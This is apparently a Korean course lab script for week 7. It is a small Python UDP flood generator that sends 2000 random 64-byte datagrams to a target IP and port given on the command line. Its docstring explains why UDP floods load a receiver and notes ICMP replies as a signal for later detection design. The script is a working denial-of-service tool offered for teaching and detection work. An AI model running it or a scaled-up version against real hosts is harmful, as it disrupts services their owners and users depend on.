"""
7주차: Flooding 트래픽 발생 스크립트 (2) - UDP Flood
- UDP는 연결 개념이 없어서(connectionless), 그냥 목적지로 데이터그램을 계속 쏘기만
  하면 된다. TCP처럼 handshake가 없으니 보내는 입장에서는 가장 단순한 Flooding.
- 서버가 그 포트를 띠리 안 열어놨어도(수신 대기 중인 UDP 소켓이 없어도) 상관없이
  전송은 계속 가능 -> 받는 쪽 네트워크 스택/대역폭 자체에 부하를 준다.
- 참고: UDP는 닫힌 포트로 보내면 라우터/호스트가 ICMP Port Unreachable을 회신할 수
  있어서, 그 ICMP 응답 자체도 관측 포인트가 될 수 있음 (8/9주차 탐지 설계에 참고).
"""

import socket
import sys
import time
import os

PACKET_COUNT = 2000
PAYLOAD_SIZE = 64        # 패킷 하나의 데이터 크기 (바이트)
PRINT_EVERY = 500


def main():
    if len(sys.argv) < 3:
        print("사용법: python3 udp_flood.py <대상IP> <대상포트>")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])
    payload = os.urandom(PAYLOAD_SIZE)

    print(f"대상: {target_ip}:{target_port}")
    print(f"UDP 패킷 {PACKET_COUNT}개 (패킷당 {PAYLOAD_SIZE}bytes) 전송")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    start = time.time()
    sent = 0
    for i in range(PACKET_COUNT):
        try:
            sock.sendto(payload, (target_ip, target_port))
            sent += 1
        except OSError as e:
            print(f"  [전송 실패] {i}번째: {e}")
        if (i + 1) % PRINT_EVERY == 0:
            print(f"  {i + 1}/{PACKET_COUNT} 전송")
    sock.close()

    elapsed = time.time() - start
    rate = sent / elapsed if elapsed > 0 else 0
    print(f"완료: {sent}개 전송, {elapsed:.2f}초 소요 (초당 약 {rate:.0f}개)")


if __name__ == "__main__":
    main()
